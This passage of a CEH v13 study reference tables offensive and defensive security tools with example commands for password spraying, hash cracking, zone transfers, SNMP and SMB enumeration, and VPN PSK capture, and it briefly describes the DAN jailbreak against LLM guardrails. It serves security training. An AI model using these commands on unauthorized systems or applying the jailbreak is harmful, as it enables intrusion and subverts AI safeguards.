# 🛠️ CEH v13 Complete Tools Reference Guide (Modules 01–20)

> **Course:** Certified Ethical Hacker (CEH v13) / Offensive Tradecraft, AI Security & SOC Engineering  
> **Scope:** All 20 CEH Modules (Traditional + AI-Powered Tools) — Purpose, Underlying Mechanics, Practical Use Cases & Command Workflows  
> **Assumed Context:** All offensive tools and commands are documented strictly for **authorized lab environments** and **scoped penetration testing engagements**.  
> **Navigation:** [🏠 CEH Master Hub](./README.md) | [📘 Mod 01](./mod-01-introduction-to-ethical-hacking.md) | [📙 Mod 02](./mod-02-footprinting-and-reconnaissance.md) | [📗 Mod 03](./mod-03-scanning-networks.md) | [📕 Mod 04–14](./2026-10-27-ceh-master-class-notes.md) | [📓 Mod 15–20](./2026-10-31-ceh-advanced-domains-notes.md) | [⚡ Cram Sheet](./test-preparation/quick-cram-cheat-sheet.md)

---

## 🧭 Executive Navigation Map

1. [How CEH Tools Map to the Hacking Lifecycle (ASCII Overview)](#1-how-ceh-tools-map-to-the-hacking-lifecycle)
2. [Module 01: Introduction to Ethical Hacking (AI, Frameworks & Crypto)](#2-module-01-introduction-to-ethical-hacking)
3. [Module 02: Footprinting and Reconnaissance (OSINT, DNS & Search Engines)](#3-module-02-footprinting-and-reconnaissance)
4. [Module 03: Scanning Networks (Discovery, Port/OS Fingerprinting & Proxying)](#4-module-03-scanning-networks)
5. [Module 04: Enumeration (Protocol-Specific Interrogation)](#5-module-04-enumeration)
6. [Module 05: Vulnerability Analysis (Enterprise & Web Assessment)](#6-module-05-vulnerability-analysis)
7. [Module 06: System Hacking (Cracking, AD Exploitation & Post-Exploitation)](#7-module-06-system-hacking)
8. [Module 07: Malware Threats (Static/Dynamic Analysis & Detection)](#8-module-07-malware-threats)
9. [Module 08: Sniffing (Packet Capture, MITM & Layer 2 Attacks)](#9-module-08-sniffing)
10. [Module 09: Social Engineering (Phishing, AiTM Proxies & Pretexting)](#10-module-09-social-engineering)
11. [Module 10: Denial-of-Service (Stress Testing, Floods & L7 Exhaustion)](#11-module-10-denial-of-service)
12. [Module 11: Session Hijacking (Web Proxies & Token Interception)](#12-module-11-session-hijacking)
13. [Module 12: Evading IDS, Firewalls, and Honeypots (NIDS, NGFW, SIEM & Evasion)](#13-module-12-evading-ids-firewalls-and-honeypots)
14. [Module 13: Hacking Web Servers (Server Recon, Fuzzing & TLS Auditing)](#14-module-13-hacking-web-servers)
15. [Module 14: Hacking Web Applications (DAST, Parameter Fuzzing & XSS)](#15-module-14-hacking-web-applications)
16. [Module 15: SQL Injection (SQL/NoSQL & Injection Automation)](#16-module-15-sql-injection)
17. [Module 16: Hacking Wireless Networks (802.11 Recon, Handshakes & WIPS)](#17-module-16-hacking-wireless-networks)
18. [Module 17: Hacking Mobile Platforms (Static, Dynamic & Runtime Hooking)](#18-module-17-hacking-mobile-platforms)
19. [Module 18: IoT and OT Hacking (Firmware, Hardware Buses & ICS/SCADA)](#19-module-18-iot-and-ot-hacking)
20. [Module 19: Cloud Computing and Containers (CSPM, IAM, Kubernetes & EDR)](#20-module-19-cloud-computing-and-containers)
21. [Module 20: Cryptography (PKI, Hashing & Cryptanalysis)](#21-module-20-cryptography)
22. [Cross-Module CEHv13 AI-Powered Tools Matrix and Threat Model](#22-cross-module-cehv13-ai-powered-tools-matrix-and-threat-model)
23. [Big Picture: How All CEH Tools Connect Together](#23-big-picture-how-all-ceh-tools-connect-together)
24. [Real-Time Technical Scenario: Multi-Module Red Team Chain vs. SOC Triage](#24-real-time-technical-scenario-multi-module-red-team-chain-vs-soc-triage)
25. [My Understanding Check](#25-my-understanding-check)

---

## 1. How CEH Tools Map to the Hacking Lifecycle

Security tools are not standalone "magic buttons"—every tool is an **automated wrapper around a specific protocol, API, or operating system behavior**. Understanding *which layer* a tool operates on explains both **why it works** and **how defenders detect it**.

```
+======================================================================================+
|                    CEH v13 END-TO-END TOOLCHAIN & DEFENSE MAP                        |
+======================================================================================+
|                                                                                      |
|  [1. RECON (Mod 02)] ---> [2. SCAN (Mod 03)] ---> [3. ENUMERATE (Mod 04-05)]         |
|  Shodan, Censys, dig,     Nmap, Masscan,          enum4linux, snmpwalk, ldapsearch,  |
|  theHarvester, Amass,     Hping3, Netcat,         showmount, ike-scan, Nessus,       |
|  Maltego, crt.sh          p0f, Proxychains        Qualys VMDR, Nuclei, Nikto         |
|           |                       |                          |                       |
|           v                       v                          v                       |
|  [4. GAIN ACCESS (Mod 06, 09, 11, 13-18)]                                            |
|   |-- Network/AD : Hydra, Hashcat, Responder, Impacket, Metasploit, Bettercap        |
|   |-- Web/SQLi   : Burp Suite, Caido, OWASP ZAP, ffuf, SQLMap, NoSQLMap, Dalfox      |
|   |-- Social/AiTM: SET, Gophish, Evilginx2                                           |
|   |-- Wireless   : aircrack-ng, hcxdumptool, Kismet, Wifite, Reaver, Wifiphisher     |
|   |-- Mobile/IoT : ADB, MobSF, Frida, Objection, Binwalk, OpenOCD, modpoll           |
|   '-- Cloud      : Pacu, ROADtools, kube-hunter                                      |
|           |                                                                          |
|           v                                                                          |
|  [5. POST-EXPLOIT & MAINTAIN (Mod 06-07, 19)]                                        |
|   Mimikatz, Rubeus, BloodHound, LinPEAS/WinPEAS, Cobalt Strike, Ghidra, x64dbg       |
|                                                                                      |
+--------------------------------------------------------------------------------------+
|  [BLUE TEAM / SOC COUNTER-LAYER (Mod 07, 12, 16, 18, 19)]                            |
|  Wireshark, TShark, Snort, Suricata, Zeek, Palo Alto NGFW, Splunk, Elastic EDR,      |
|  YARA, Cowrie, Falco, Trivy, Cisco Adaptive wIPS, Defender for IoT                   |
+======================================================================================+
```

---

## 2. Module 01: Introduction to Ethical Hacking

Module 01 focuses on security governance, threat modeling, risk math, and **ChatGPT/LLM-powered ethical hacking assistants** (both legitimate copilots and adversarial/uncensored threat models). See [Module 01 AI Notes](./mod-01-introduction-to-ethical-hacking.md#gpt-powered-security-tools--llm-landscape).

### A. Core Governance, Risk & AI Copilots

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **ShellGPT (`sgpt`)** | CLI wrapper connecting local terminal shells to LLM APIs (`--shell`, `--code`, `--chat`) so prompts generate, explain, or pipe OS/security commands directly. | **Use Case:** Rapidly generating Nmap/Splunk/Bash one-liners or parsing noisy scan output directly in Linux.<br>**Example:** `sgpt --shell "scan top 100 ports without ping"` |
| **PentestGPT** | Stateful LLM companion tracking assessment context across stages (**Recon -> Enum -> Exploit**) instead of forgetting prior findings between turns. | **Use Case:** Guiding structured pentest workflows and recommending next-step commands based on raw tool output. |
| **HackerGPT (`chat.hackerai.co`)** | Cybersecurity-tuned LLM assistant optimized on security datasets for CVE analysis, tool flags, and exploit/script drafting. | **Use Case:** Explaining obscure CVE mechanics, drafting Python stagers, and formatting pentest findings. |
| **BurpGPT** | Burp Suite extension forwarding captured HTTP request/response pairs to an LLM to flag anomalous business logic or hidden parameters. | **Use Case:** Passive AI triage of large web proxy histories to reduce false positives and spot missed IDOR/SSRF flaws. |
| **BugBountyGPT / BugHunterGPT** | Custom GPT agents tuned for web bug-bounty methodology, injection-point triage, and platform-ready vulnerability reporting. | **Use Case:** Reviewing HTTP parameters for XSS/SSRF/race-condition leads and drafting clear PoC reports. |
| **Hacking APIs GPT** | Specialized GPT focused on REST/GraphQL API schema analysis, authorization checks (BOLA), and automated API test ideas. | **Use Case:** Auditing Swagger/OpenAPI specs and generating structured API test cases. |
| **h4ckGPT / GP(en)T(ester) / GPT White Hack / Ethical Hacker GPT** | Task-focused ChatGPT variants: `h4ckGPT` & `GP(en)T(ester)` assist red-team/AD/C2 workflows; `GPT White Hack` & `Ethical Hacker GPT` add guardrails for risk assessment and defensive remediation. | **Use Case:** Accelerating scoped assessments or learning defensive remediation patterns without relying on blind copy-paste. |
| **CybGPT / HackerNewsGPT** | `CybGPT` integrates threat intelligence with incident-response automation; `HackerNewsGPT` summarizes live threat feeds and vulnerability news. | **Use Case:** SOC/SecOps triage, CVE awareness, and rapid incident-response playbook drafting. |
| **AutoGPT** | Autonomous recursive LLM agent framework that breaks a high-level goal into sub-tasks, invokes tools, and iterates without step-by-step human prompting. | **Use Case:** Chaining multi-step OSINT/scanning automation from a single objective (requires strict human RoE guardrails). |
| **MITRE ATT&CK Navigator** | Web-based matrix visualizer mapping adversary **Tactics, Techniques, and Procedures (TTPs)** via JSON layers. | **Use Case:** Blue teams color-code SIEM detection coverage gaps; Red teams plan adversary emulation scopes. |
| **CVSS Calculator (v3.1 / v4.0)** | Standardized scoring engine calculating severity (`0.0–10.0`) from **Attack Vector**, **Complexity**, **Privileges**, and **CIA Impact**. | **Use Case:** Prioritizing patching SLAs objectively in vulnerability reports (e.g., differentiating Network `AV:N` from Local `AV:L`). |
| **OpenSSL (CLI)** | Cryptographic toolkit implementing TLS, X.509 certificate handling, hashing, and symmetric/asymmetric ciphers. | **Use Case:** Verifying file integrity (**hashes**), generating keypairs, and validating digital signatures in foundational security labs. |

### B. Uncensored, Adversarial & AI-Risk Models (Studied for Threat Awareness)

| Tool / Concept | Short Explanation (Why & How It Works) | Security Significance & Use Case |
| :--- | :--- | :--- |
| **WormGPT / FraudGPT** | Uncensored threat-actor LLMs (built on open-source GPT-J / dark-web datasets without safety alignment) sold on underground forums/Telegram. | **Significance:** Lowers the barrier for attackers to craft grammatically flawless **BEC phishing**, carding scripts, and polymorphic malware lures. |
| **FreedomGPT** | Locally runnable, uncensored open-source LLM operating offline with zero cloud telemetry or content filters. | **Use Case:** Privacy-first offline security research where sensitive client logs cannot leave an air-gapped lab. |
| **PoisonGPT** | Proof-of-concept tool demonstrating **LLM model poisoning**—altering open-source model weights to inject hidden false facts or backdoors while passing standard benchmarks. | **Significance:** Highlights **AI supply-chain security** risks when downloading unverified HuggingFace/open-weight models. |
| **ChaosGPT** | Unconstrained autonomous agent experiment studied in CEH to illustrate emergent risks when autonomous AI loops operate without guardrails. | **Significance:** Demonstrates why human-in-the-loop controls and sandboxing are mandatory for autonomous AI agents. |
| **ChatGPT + DAN Prompt** | Not a tool, but an **adversarial jailbreak technique** ("Do Anything Now") forcing roleplay personas to bypass refusal guardrails. | **Significance:** Explains prompt-injection/jailbreak risks when building enterprise LLM applications. |

---

## 3. Module 02: Footprinting and Reconnaissance

Footprinting tools gather intelligence **before touching target sockets directly** (passive OSINT) or via **standard protocol lookups** (DNS/WHOIS). For full mechanics, see [Module 02 Notes](./mod-02-footprinting-and-reconnaissance.md).

### A. Passive Search Engines & Threat-Intel Platforms

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Google Dorks / GHDB** | Uses search-engine indexing operators (`site:`, `inurl:`, `filetype:`, `intitle:`) to locate unintentionally crawled sensitive pages. | **Use Case:** Finding exposed `.env` files, admin portals, SQL dumps, or login panels without sending packets to the target.<br>**Example:** `site:target.com filetype:pdf` or `inurl:admin` |
| **Shodan** | Continuously scans IPv4/IPv6 space and indexes **raw service banners**, headers, and industrial protocol metadata. | **Use Case:** Discovering exposed **Modbus (502)**, RDP, cameras, or unauthenticated databases belonging to a target ASN.<br>**Example:** `org:"Target Corp" port:502` |
| **Censys** | Indexes host services alongside deep **X.509 TLS certificate chains**, enabling correlation via certificate Subject Alternative Names (SANs). | **Use Case:** Uncovering shadow subdomains and origin servers hiding behind CDNs via shared TLS certificates. |
| **FOFA / ZoomEye** | Global cyberspace asset search engines with rich HTTP body, header, and title query syntax (especially strong across APAC networks). | **Use Case:** Cross-validating external attack surface assets missed by Shodan or Censys. |
| **crt.sh** | Public web/SQL interface querying **Certificate Transparency (CT)** logs where CAs must publicly log every issued TLS cert. | **Use Case:** Passively enumerating internal-sounding or forgotten subdomains (`dev-api.target.com`) from TLS issuance history. |
| **Grep.app / Searchcode** | Code-search engines indexing millions of public Git repositories for literal strings and regex patterns. | **Use Case:** Hunting leaked API keys, hardcoded passwords, or internal endpoints committed by developers. |
| **PublicWWW** | Indexes raw HTML/JavaScript source code of websites rather than visible rendered text. | **Use Case:** Pivoting across related domains owned by the same org using shared **Google Analytics (`UA-` / `G-`)** or JS snippets. |
| **Hunter.io** | Aggregates public web mentions to infer corporate email naming patterns (e.g., `{first}.{last}@target.com`). | **Use Case:** Building realistic target email lists for password spraying or authorized phishing simulations. |
| **IntelX / DeHashed** | Searchable archives of historical data breaches, paste sites, WHOIS records, and leaked credential pairs. | **Use Case:** Checking whether target employees reuse leaked plaintext passwords (**credential stuffing** risk assessment). |
| **URLScan.io** | Headless browser sandbox that renders a URL and logs every DOM change, cookie, screenshot, and outbound API call. | **Use Case:** Safely inspecting suspicious phishing URLs or mapping third-party JS dependencies of a target web app. |
| **GreyNoise** | Tracks internet-wide mass scanners and botnets to classify IPs as benign research, opportunistic noise, or targeted threats. | **Use Case:** SOC alert triage—filtering out opportunistic Shodan/Mirai background noise from targeted reconnaissance. |
| **LeakIX / BinaryEdge** | Automated scanners highlighting misconfigured services (open `.git`, Elasticsearch, Docker APIs) and historical host snapshots. | **Use Case:** Rapid external exposure auditing for accidentally public databases or source-code repositories. |

### B. DNS, Network Path, WHOIS & OSINT Automation

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **`whois`** | Queries **RFC 3912** RIR databases (ARIN, RIPE, APNIC) over **TCP/43** for domain registration, nameservers, and CIDR netblocks. | **Use Case:** Identifying IP netblock ownership and authoritative nameservers before scanning.<br>**Example:** `whois -h whois.arin.net 192.0.2.10` |
| **`dig` / `nslookup`** | DNS client utilities querying specific record types (`A`, `MX`, `TXT`, `SRV`, `SOA`) and attempting **AXFR zone transfers (TCP/53)**. | **Use Case:** Extracting mail gateways, **SPF/DKIM/DMARC** posture, and misconfigured full DNS zone dumps.<br>**Example:** `dig axfr @ns1.target.com target.com` |
| **`traceroute` / `tcptraceroute`** | Sends packets with incrementing **IP TTL (`1, 2, 3...`)** so each router replies with **ICMP Time Exceeded**, mapping the hop path. `tcptraceroute` uses **TCP SYN (80/443)** to bypass ICMP-blocking firewalls. | **Use Case:** Identifying perimeter firewall hops and routing paths when standard ICMP probes are dropped.<br>**Example:** `traceroute -T -p 443 target.com` |
| **theHarvester** | Queries multiple OSINT APIs/engines (`crt.sh`, Bing, DuckDuckGo, Shodan) to collect emails, subdomains, and IPs in one run. | **Use Case:** Fast initial passive footprinting of a domain.<br>**Example:** `theHarvester -d target.com -b crtsh,bing -l 500` |
| **Maltego** | Visual link-analysis platform running **Transforms** to pivot from a domain -> NS -> IP -> email -> person -> org graph. | **Use Case:** Mapping complex corporate relationships, subsidiaries, and shared infrastructure visually. |
| **Recon-ng** | Metasploit-style modular web recon framework storing discovered hosts, contacts, and credentials in a local **SQLite database**. | **Use Case:** Scriptable, repeatable OSINT pipelines with structured CSV/HTML reporting. |
| **SpiderFoot** | Event-driven OSINT automation engine with 200+ modules that recursively feed outputs of one check into the next. | **Use Case:** Hands-off, comprehensive external footprinting across DNS, breaches, threat feeds, and social platforms. |
| **FOCA** | Crawls search engines for public Office/PDF files and parses **EXIF/XML metadata** embedded by office suites. | **Use Case:** Extracting internal usernames, local UNC file paths, printer names, and OS/software versions from public PDFs/DOCX. |
| **OWASP Amass** | Graph-backed attack surface mapper combining passive API scraping, active DNS brute-forcing, and **ASN/CIDR correlation**. | **Use Case:** Deep enterprise subdomain and external asset inventory mapping.<br>**Example:** `amass enum -passive -d target.com` |
| **Wayback Machine / `lynx`** | Wayback archives historical site versions (via CDX API); `lynx -dump` strips HTML in CLI for grep/regex parsing. | **Use Case:** Recovering deleted admin endpoints from old snapshots (`web.archive.org`) or scraping emails cleanly via terminal. |

### C. AI-Powered OSINT & Recon Automation Tools (CEHv13)

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Taranis AI (`taranis.ai`)** | AI/NLP OSINT platform ingesting unstructured news, blogs, and threat feeds, scoring relevance, and compiling structured intelligence briefings. | **Use Case:** Automating situational-awareness OSINT and generating executive/threat-intel PDFs from noisy public feeds. |
| **OSS Insight (`ossinsight.io`)** | Analyzes 5+ billion GitHub events using **GPT-powered natural-language-to-SQL** querying to surface developer activity and repo health. | **Use Case:** Investigating an organization's open-source tech stack, contributor activity, and abandoned/vulnerable repositories without writing SQL. |
| **DorkGPT / DorkGenius** | GPT-driven search query generators converting plain-English asset descriptions into exact Google Dork syntax (`site:`, `inurl:`, `filetype:`). | **Use Case:** Rapidly crafting tailored dorks to locate exposed backups, login portals, or Swagger docs without memorizing every operator. |
| **Google Word Sniper** | AI-assisted keyword refiner identifying high-signal search terms and phrases to surface buried web pages. | **Use Case:** Uncovering niche or deeply indexed target documents missed by generic search terms. |
| **Cylect.io / PenLink Cobwebs** | AI-powered OSINT aggregation platforms unifying surface, deep, and social-web intelligence lookups with automated link correlation. | **Use Case:** Accelerating multi-source investigations (entity resolution, threat actor tracking, corporate exposure mapping). |
| **ChatPDF** | Conversational AI document parser indexing uploaded PDFs so analysts can query summaries, entities, and embedded facts via natural language. | **Use Case:** Quickly extracting internal org charts, vendor names, or policy details from large public corporate PDF reports. |
| **Bardeen.ai / AnyPicker** | No-code AI browser automation & visual web scrapers extracting structured datasets across multiple web pages without writing custom Python parsers. | **Use Case:** Harvesting employee directories, product catalogs, or exposed web tables cleanly into CSV/JSON for OSINT analysis. |
| **DarkGPT** | OSINT assistant powered by **GPT-4-200K** designed to query and filter compromised/leaked database archives using structured prompts. | **Use Case:** Checking exposed corporate credential/breach footprints during authorized threat-exposure assessments. |
| **Explore AI** | AI-powered YouTube search and transcript-indexing engine locating spoken mentions or demos inside video content. | **Use Case:** Finding developer conference talks, screen-shared internal URLs, or employee tech-stack disclosures on YouTube. |
| **ShellGPT (`sgpt --chat fp --shell`)** | Generates and executes custom Python footprinting scripts combining `dig`, `whois`, and `theHarvester` from a single natural-language prompt. | **Use Case:** Rapidly spinning up repeatable domain-recon automation pipelines in a lab terminal. |

---

## 4. Module 03: Scanning Networks

Scanning moves from passive intelligence to **active packet transmission**, exploiting **RFC-deterministic TCP/IP stack behaviors** to map live hosts, open ports, and firewall filtering. See [Module 03 Notes](./mod-03-scanning-networks.md).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Nmap** | Uses raw sockets to craft host-discovery probes (`-PE`, `-PS`, `-PA`), port scans (`-sS` SYN, `-sT` Connect, `-sF/-sX/-sN` Inverse, `-sA` ACK, `-sI` Idle Zombie), `-sV` version probing, `-O` TCP/IP stack OS fingerprinting, and **NSE scripts**. | **Use Case:** Primary network mapping tool for discovering live hosts, open ports, service versions, and firewall statefulness.<br>**Example:** `nmap -sS -sV -O -T4 -p- 10.10.10.0/24` |
| **Hping3** | Low-level TCP/IP packet crafter giving full manual control over flags (`-S`, `-F`, `-A`), source IP spoofing (`-a`), and **IPID** inspection. | **Use Case:** Testing firewall ACLs rule-by-rule, verifying **Idle Scan zombie IPID predictability** (`-S -r`), and crafting custom probes.<br>**Example:** `hping3 -S -p 80 -c 5 10.10.10.5` |
| **Masscan** | Asynchronous **stateless** TCP scanner bypassing the OS kernel TCP stack via its own transmit/receive engine (`--rate` up to millions of pps). | **Use Case:** Rapidly sweeping massive `/8` or `/16` enterprise CIDR blocks before handing live ports to Nmap for `-sV`.<br>**Example:** `masscan 10.0.0.0/8 -p80,443,445 --rate=10000` |
| **ZMap** | Single-packet stateless scanner engineered for **internet-wide single-port research** using a cyclic multiplicative group to permute IPs without storing state. | **Use Case:** Conducting rapid internet-scale surveys on a single port (e.g., TLS/443 or SSH/22 exposure audits). |
| **Unicornscan** | Asynchronous scanner separating packet **sender** and **listener** processes for high-speed TCP/UDP stimulus-response analysis. | **Use Case:** Fast UDP/TCP scanning and estimating target OS TTL/stack responses across large subnets. |
| **Netcat (`nc`)** | "TCP/IP Swiss Army Knife" opening raw TCP/UDP sockets to send/receive arbitrary bytes without protocol overhead. | **Use Case:** Manual **banner grabbing**, port connectivity checks, file transfers, and authorized bind/reverse shells.<br>**Example:** `nc -nv 10.10.10.5 21` |
| **p0f** | **Passive OS fingerprinter** inspecting captured SYN/SYN-ACK packets (TTL, Window Size, MSS, TCP option order) with zero active probes. | **Use Case:** Silently identifying client/server OSes on a tapped SPAN port or bastion host without triggering IDS scan alerts.<br>**Example:** `p0f -i eth0` |
| **Proxychains-ng** | Uses `LD_PRELOAD` to intercept dynamically linked `connect()` libc calls and tunnel TCP streams through **SOCKS4/5 or HTTP proxies** (note: raw ICMP/SYN scans bypass it). | **Use Case:** Routing `nmap -sT` (TCP Connect) or `curl` through an SSH dynamic pivot (`-D`) or Tor chain into internal subnets.<br>**Example:** `proxychains4 nmap -sT -Pn -p 80,445 172.16.1.10` |
| **Angry IP / Advanced IP Scanner** | Lightweight multi-threaded GUI ping and port sweepers. | **Use Case:** Quick visual host/MAC/NetBIOS discovery on local LANs when CLI raw-packet tools aren't required. |

---

## 5. Module 04: Enumeration

Unlike scanning (which asks *"is port X open?"*), enumeration establishes **active protocol connections** to extract usernames, shares, OIDs, directory trees, and service configurations. See [Module 04 Notes](./2026-10-27-ceh-master-class-notes.md#2-module-04-advanced-protocol-enumeration).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Enum4linux / Enum4linux-ng** | Automated wrapper around `smbclient`, `rpcclient`, `net`, and `nmblookup` targeting **SMB (139/445)** and **NetBIOS (137)**. | **Use Case:** Extracting Windows/Samba users, groups, share lists, OS info, and password policies via null or authenticated sessions.<br>**Example:** `enum4linux-ng -A 10.10.10.20` |
| **`smbclient` / `rpcclient`** | `smbclient` acts like an FTP client for SMB shares; `rpcclient` queries Windows **MS-RPC** pipes (`SAMR`, `LSARPC`) over SMB. | **Use Case:** Testing anonymous (`-N`) share read/write access and enumerating domain users/RIDs via `enumdomusers`.<br>**Example:** `smbclient -L //10.10.10.20 -N` |
| **NetExec (`nxc`) / CrackMapExec** | Multi-protocol post-discovery Swiss army knife automating SMB, WinRM, LDAP, MSSQL, and SSH enumeration and credential validation. | **Use Case:** Rapidly checking SMB signing status, enumerating shares, or testing credentials across an entire subnet.<br>**Example:** `nxc smb 10.10.10.0/24 --shares -u '' -p ''` |
| **`nbtscan`** | Sends **NetBIOS Status Query** packets over **UDP/137** and decodes 16-byte NetBIOS name-table suffixes (`<00>`, `<20>`, `<1C>`). | **Use Case:** Identifying hostnames, workgroups/domains, and Domain Controllers (`<1C>`) across a LAN subnet. |
| **`onesixtyone`** | High-speed asynchronous **SNMP (UDP/161)** scanner brute-forcing community strings (`public`, `private`) without waiting per packet. | **Use Case:** Rapidly discovering misconfigured SNMPv1/v2c read/write community strings across network devices.<br>**Example:** `onesixtyone -c community.txt -i ips.txt` |
| **`snmpwalk` / `snmp-check`** | Traverses hierarchical **SNMP MIB trees** via `GETNEXT` requests to dump **OIDs** (interfaces, routing tables, running processes). | **Use Case:** Harvesting installed software, local users, and open ports from switches/servers with exposed community strings.<br>**Example:** `snmpwalk -v2c -c public 10.10.10.20 1.3.6.1.2.1.25.4.2.1.2` |
| **`ldapsearch` / `windapsearch`** | Queries **LDAP (TCP/389)** or **LDAPS (636)** directory trees (`NamingContexts`, `objectClass=user`) for Active Directory objects. | **Use Case:** Dumping AD usernames, email addresses, group memberships, and description fields (sometimes holding passwords).<br>**Example:** `ldapsearch -x -H ldap://10.10.10.10 -b "dc=corp,dc=local"` |
| **`ntpq` / `ntpdc`** | Queries **NTP (UDP/123)** servers for stratum, peer associations, and (on legacy servers) the `monlist` cache of recent clients. | **Use Case:** Identifying internal peer IPs and testing for **NTP amplification DoS** (`monlist` reflection) vulnerabilities.<br>**Example:** `ntpdc -n -c monlist 10.10.10.20` |
| **`showmount` / `rpcinfo`** | Queries **RPC Portmapper (TCP/UDP 111)** and **mountd** to list exported **NFS (2049)** filesystems and export options. | **Use Case:** Finding world-mountable shares or **`no_root_squash`** exports that allow root-owned SUID privilege escalation.<br>**Example:** `showmount -e 10.10.10.20` |
| **`smtp-user-enum` / `swaks`** | `smtp-user-enum` automates **SMTP (25/587)** `VRFY`, `EXPN`, and `RCPT TO` probes; `swaks` is a flexible SMTP transaction crafter. | **Use Case:** Validating valid internal mailbox usernames and testing open mail relays or SPF/DMARC enforcement.<br>**Example:** `smtp-user-enum -M VRFY -U users.txt -t 10.10.10.25` |
| **`ike-scan`** | Sends **IKE Phase 1 (UDP/500)** proposals to VPN gateways; in **Aggressive Mode**, servers return a hashable **Pre-Shared Key (PSK)** payload. | **Use Case:** Fingerprinting IPsec VPN concentrators and capturing Aggressive Mode PSK hashes for offline cracking.<br>**Example:** `ike-scan -A -M 10.10.10.1` |
| **ShellGPT (`sgpt`) Enumeration Workflows** | Generates targeted Nmap NSE SMB commands or full multi-step Bash/Python scripts (ping sweep -> port scan -> SMB/SNMP enum) and parses raw tables. | **Use Case:** Automating `/24` subnet enumeration pipelines and extracting valid usernames/shares from verbose NSE output.<br>**Example:** `nmap -p 445 --script smb-enum-shares 10.10.10.22 \| sgpt "Summarize readable shares"` |

---

## 6. Module 05: Vulnerability Analysis

Vulnerability scanners match discovered service banners, OS patch levels, and configuration states against **CVE/NVT/plugin signature databases** (and increasingly, live safe proof-of-concept templates).

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Tenable Nessus** | Client-server scanner executing modular **NASL plugins** to run authenticated (SSH/WinRM) or unauthenticated vulnerability checks. | **Use Case:** Standard enterprise/consulting vulnerability assessments with rich compliance and CVSS-prioritized reports. |
| **Qualys VMDR** | Cloud-native platform combining **lightweight continuous host agents** with network appliances to correlate assets, CVEs, and patch telemetry. | **Use Case:** Continuous enterprise-wide **Vulnerability Management, Detection, and Response** across hybrid/remote fleets. |
| **Greenbone OpenVAS** | Open-source vulnerability scanning engine driven by daily-updated **Network Vulnerability Tests (NVTs)**. | **Use Case:** Free, self-hosted network CVE scanning in internal labs and budget-conscious environments. |
| **Nikto** | Perl-based web server scanner checking 6,700+ known dangerous default files, outdated server headers, and insecure HTTP methods. | **Use Case:** Quick baseline web server hygiene scan (noisy—intentionally triggers signatures).<br>**Example:** `nikto -h http://10.10.10.30` |
| **Nuclei** | Fast, YAML-template-driven scanner matching exact HTTP requests, DNS records, or TCP banners against community CVE/misconfig templates. | **Use Case:** Targeted, low-false-positive verification of newly disclosed CVEs and exposed admin/cloud panels.<br>**Example:** `nuclei -u https://target.com -severity critical,high` |

### AI-Powered Vulnerability Assessment Tools (CEHv13)

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Equixly** | AI-powered **API vulnerability assessment** engine using ML to learn API logic, detect shadow endpoints, and uncover business-logic blind spots. | **Use Case:** Continuously testing REST/GraphQL APIs for BOLA/IDOR and auth bypasses missed by static signature scanners. |
| **SmartScanner (`thesmartscanner.com`)** | Combines supervised and unsupervised ML to baseline normal web app behavior and flag anomalous responses in real time. | **Use Case:** Automated web vulnerability scanning with reduced false positives across dynamic single-page or custom web apps. |
| **CodeDefender / Corgea / Coderbuds** | AI-driven **SAST & auto-remediation** platforms scanning source code repositories, prioritizing real exploitability, and generating secure patch PRs. | **Use Case:** Shift-left DevSecOps triage—identifying code flaws and producing developer-ready fixes automatically. |
| **Fluxguard** | AI behavioral analysis tool monitoring networks, applications, and systems for anomalous traffic and configuration vulnerabilities. | **Use Case:** Continuous risk detection combining infrastructure telemetry with ML anomaly baselining. |
| **DryRun Security / Beagle Security / Hackules / Pentest Copilot** | AI-enhanced offensive/AppSec platforms blending automated OWASP Top 10 testing, contextual PR security reviews, and guided exploitation workflows. | **Use Case:** Accelerating web/API pentesting and CI/CD pull-request risk checks with prioritized remediation guidance. |
| **ShellGPT (`sgpt`) VA Automation** | Wraps `nikto`, `nmap --script vuln`, and Python `subprocess` loops via `--code`/`--shell` to scan target lists and summarize CVEs. | **Use Case:** Chaining Nmap NSE vuln checks with Nikto across multi-host IP lists (`scans.txt`) in one AI-generated script. |

---

## 7. Module 06: System Hacking

System hacking covers **credential attacks**, **Active Directory / Kerberos abuse**, **exploitation**, **privilege escalation**, **persistence**, and **anti-forensics**.

### A. Online & Offline Password Cracking

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
| **Hydra / Medusa** | Multi-threaded online authentication brute-forcers automating login attempts across SSH, FTP, SMB, RDP, and HTTP forms. | **Use Case:** Controlled password spraying against exposed login services (respecting account lockout thresholds).<br>**Example:** `hydra -L users.txt -p 'Winter2026!' ssh://10.10.10.20` |
| **Hashcat** | GPU-accelerated (`OpenCL`/`CUDA`) offline password cracker supporting 350+ hash modes (NTLM `-m 1000`, Kerberoast `-m 13100`, NetNTLMv2 `-m 5600`). | **Use Case:** High-speed offline cracking of dumped hashes using wordlists + mutation rules (`.rule`) or masks.<br>**Example:** `hashcat -m 1000 ntlm.txt rockyou.txt -r best64.rule` |
| **John the Ripper (`john`)** | Flexible CPU/GPU cracker bundled with `*2john` utilities (`zip2john`, `ssh2john`, `keepass2john`) that convert files into crackable hash strings. | **Use Case:** Extracting and cracking protected archives, SSH private keys, or `/etc/shadow` hashes.<br>**Example:** `zip2john secret.zip > hash.txt && john --wordlist=rockyou.txt hash.txt` |
| **Ophcrack** | Uses **precomputed Rainbow Tables** (time-memory trade-off) to reverse legacy Windows **LM** and weak **NTLM** hashes rapidly. | **Use Case:** Demonstrating why legacy LM hashing (`<=14` chars, split into 7-char uppercase chunks) is broken within seconds. |

### B. Active Directory, Kerberos & Exploitation

| Tool | Short Explanation (Why & How It Works) | Primary Use Case & Practical Workflow |
| :--- | :--- | :--- |
